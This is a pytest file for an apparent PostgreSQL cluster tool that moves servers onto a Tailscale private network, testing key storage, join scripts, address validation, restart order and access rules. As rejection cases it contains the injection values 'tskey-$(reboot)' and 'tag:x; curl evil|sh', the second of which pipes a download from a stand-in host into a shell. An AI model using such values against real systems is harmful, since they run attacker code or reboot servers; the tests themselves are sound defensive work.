"""The private network: Tailscale between the servers."""
from __future__ import annotations

import base64
import os
import stat
import subprocess

import pytest

from ha_control import config as cfg
from ha_control import mesh
from ha_control import pki
from ha_control import provision as pv
from ha_control import secrets as pgpass
from ha_control import security
from ha_control import transport as t
from ha_control import validate as v

KEY = "tskey-auth-kAbCdEf123-SECRETSECRETSECRET"
IPS = {"db-1": "100.64.0.1", "db-2": "100.64.0.2", "reports": "100.64.0.9"}


def _cluster(copies=False):
    nodes = [cfg.Node(name=f"db-{i}", host=f"10.0.0.{i}", port=5432,
                      superuser="ha_monitor", admin_user="ha_admin",
                      databases=["appdb"], allowed_roles=["primary", "replica"])
             for i in (1, 2)]
    c = cfg.Cluster(primary="db-1", nodes=nodes, pg_version=16,
                    control_cidrs=["10.0.0.100/32"], sslmode="verify-full",
                    ssl_root_cert="/x/ca.crt")
    if copies:
        c.logical.append(cfg.LogicalCopy(name="reports", host="10.0.0.9",
                                         databases=["appdb"], source="db-1"))
    return c


@pytest.fixture()
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("HA_CONTROL_PKI_DIR", str(tmp_path / "pki"))
    monkeypatch.setenv("HA_CONTROL_PGPASSFILE", str(tmp_path / "pgpass"))
    monkeypatch.setenv("HA_CONTROL_SSH_SECRET_DIR", str(tmp_path / "secrets"))
    pki.CA().init()
    monkeypatch.setattr(t, "_key_for", lambda node: None)
    for h in ("10.0.0.1", "10.0.0.2"):
        pgpass.write_entry(h, 5432, "replicator", "repl-pw")
        pgpass.write_entry(h, 5432, "ha_logical", "logical-pw")
    return tmp_path


def _syntax_ok(script):
    p = subprocess.run(["bash", "-n"], input=script, text=True, capture_output=True)
    assert p.returncode == 0, p.stderr


def test_the_key_is_stored_write_only(env):
    with pytest.raises(mesh.MeshError, match="not a Tailscale auth key"):
        mesh.set_auth_key("tskey-$(reboot)")
    fp = mesh.set_auth_key(KEY)
    path = env / "secrets" / "tailscale-authkey"
    assert stat.S_IMODE(os.stat(path).st_mode) == 0o600
    st = mesh.state(_cluster())
    assert st["key"] == {"stored": True, "fingerprint": fp}
    assert KEY not in repr(st)
    assert mesh.clear_auth_key() and mesh.auth_key() is None


def test_the_join_script_keeps_the_key_off_the_command_line():
    s = mesh.up_script("db_1", ["tag:pg"])
    _syntax_ok(s)
    assert "tskey" not in s
    assert 'read -r key' in s and '--auth-key="file:$keyfile"' in s
    assert "rm -f \"$keyfile\"" in s
    for flag in ("--ssh=false", "--accept-dns=false", "--accept-routes=false",
                 "--advertise-tags=tag:pg", "--hostname=db-1"):
        assert flag in s
    with pytest.raises(v.ValidationError):
        mesh.up_script("db-1", ["tag:x; curl evil|sh"])


def test_packages_come_from_a_checked_repository():
    s = mesh.repo_script(mesh.TS_FINGERPRINT)
    _syntax_ok(s)
    assert mesh.TS_FINGERPRINT in s and "refusing to trust it" in s
    assert "| sh" not in s and "install.sh" not in s


def test_only_tailscale_addresses_are_accepted():
    assert mesh.parse_ip("noise\nmesh_ip=100.101.102.103\n") == "100.101.102.103"
    with pytest.raises(v.ValidationError):
        mesh.parse_ip("mesh_ip=10.0.0.5")
    c = _cluster()
    c.nodes[1].mesh_ip = "8.8.8.8"
    with pytest.raises(cfg.ConfigError):
        c.validate()


def test_the_plan_needs_a_key_and_consent(env):
    with pytest.raises(mesh.MeshError, match="auth key"):
        mesh.plan(_cluster(), {}, lambda f: None)
    mesh.set_auth_key(KEY)
    with pytest.raises(mesh.MeshError, match="restart"):
        mesh.plan(_cluster(), {}, lambda f: None)
    p = mesh.plan(_cluster(copies=True), {"restart_ok": True}, lambda f: None)
    names = [s.name for s in p.steps]
    assert names[:6] == ["install: db-1", "join: db-1", "install: db-2",
                         "join: db-2", "install: reports", "join: reports"]
    # Replicas restart before the primary; the primary is restarted last.
    assert names.index("restart: db-2") < names.index("restart: db-1")
    assert "repoint: db-2" in names and "repoint: db-1" not in names
    assert "subscriptions: reports" in names and names[-1] == "verify"


def test_moved_servers_are_not_restarted_again(env):
    mesh.set_auth_key(KEY)
    c = _cluster()
    c.mesh = {"tags": ["tag:ha-control"], "moved": ["db-1", "db-2"]}
    p = mesh.plan(c, {}, lambda f: None)  # no restart_ok needed
    assert not any(s.name.startswith("restart") for s in p.steps)
    assert "access: db-1" in [s.name for s in p.steps]


def test_building_the_network(env, monkeypatch):
    mesh.set_auth_key(KEY)
    c = _cluster(copies=True)
    saved = _cluster(copies=True)
    sent = []

    def fake_ssh(host, script, **kw):
        sent.append((host, script, kw.get("input")))
        if "mesh_ip=" in script:
            name = {"10.0.0.1": "db-1", "10.0.0.2": "db-2", "10.0.0.9": "reports"}[host]
            return t.SSHResult(f"mesh_ip={IPS[name]}\n", "", 0)
        return t.SSHResult("ok", "", 0)
    monkeypatch.setattr(t, "ssh_exec", fake_ssh)
    monkeypatch.setattr(t, "query", lambda dsn, sql, **k: t.SQLResult(
        ["application_name", "addr", "state"], [("db-2", IPS["db-2"], "streaming")]))
    monkeypatch.setattr("ha_control.replication._ca_pem", lambda: "CA")

    p = mesh.plan(c, {"restart_ok": True}, lambda f: f(saved))
    mesh.execute(c, p, log=lambda m: None)

    # The topology remembers the addresses and what was moved.
    assert [n.mesh_ip for n in saved.nodes] == [IPS["db-1"], IPS["db-2"]]
    assert saved.logical[0].mesh_ip == IPS["reports"]
    assert sorted(saved.mesh["moved"]) == ["db-1", "db-2"]
    # The key travelled on stdin only, and only to the joins.
    for host, script, stdin in sent:
        assert KEY not in script
        if stdin and KEY in stdin:
            assert "mesh_ip=" in script
    # Certificates name the mesh address; PostgreSQL listens on it.
    sans = " ".join(pki.CA().status(["db-2"])["nodes"]["db-2"]["sans"])
    assert IPS["db-2"] in sans and "10.0.0.2" in sans
    assert f"localhost,10.0.0.2,{IPS['db-2']}" in pv.render_conf(c.node("db-2"), 16)
    # Replication and the copy go over the mesh; pg_hba admits each /32.
    assert f"host={IPS['db-1']}" in pv.replication_conninfo(c.primary_node, c.node("db-2"))
    hba = security.hba_conf(c, c.control_cidrs, c.app_cidrs)
    for ip in IPS.values():
        assert f"{ip}/32" in hba
    assert "0.0.0.0/0" not in [l.split()[3] for l in hba.splitlines()
                               if l.startswith("hostssl")]
    host, _, sql = next(x for x in sent if x[2] and "ALTER SUBSCRIPTION" in x[2])
    assert host == "10.0.0.9"
    assert f"host={IPS['db-1']}" in sql and "logical-pw" not in sql
    # Every passfile pushed holds both addresses of each node.
    bodies = [base64.b64decode(i).decode() for h, s, i in sent
              if i and "echo 'updated " in s]
    assert bodies and all(IPS["db-1"] in b and "10.0.0.1" in b for b in bodies)


def test_a_server_not_on_the_mesh_is_reached_directly():
    c = _cluster()
    c.nodes[0].mesh_ip = IPS["db-1"]
    # db-2 has not joined, so it streams from db-1's own address.
    assert "host=10.0.0.1 " in pv.replication_conninfo(c.primary_node, c.node("db-2"))


def test_pgdog_on_the_mesh_is_admitted_by_its_mesh_address(env):
    c = _cluster()
    c.pooler = cfg.Pooler(name="pgdog", host="10.0.0.2", port=6432)
    c.nodes[1].mesh_ip = IPS["db-2"]
    hba = security.hba_conf(c, c.control_cidrs, [])
    assert any(l.startswith("hostssl") and f"{IPS['db-2']}/32" in l and " all " in l
               for l in hba.splitlines())


def test_the_store_keeps_mesh_state(env, monkeypatch, tmp_path):
    from ha_control import store as store_mod
    monkeypatch.setenv("HA_CONTROL_STORE", str(tmp_path / "s.enc"))
    monkeypatch.setenv("HA_CONTROL_STORE_KEY", "a-long-test-store-key-123")
    c = _cluster(copies=True)
    c.nodes[1].mesh_ip = IPS["db-2"]
    c.logical[0].mesh_ip = IPS["reports"]
    c.mesh = {"tags": ["tag:pg"], "moved": ["db-2"]}
    s = store_mod.get_store()
    s.save(c)
    back = s.load()
    assert back.node("db-2").mesh_ip == IPS["db-2"]
    assert back.node("db-1").mesh_ip is None
    assert back.logical[0].mesh_ip == IPS["reports"]
    assert back.mesh == {"tags": ["tag:pg"], "moved": ["db-2"]}
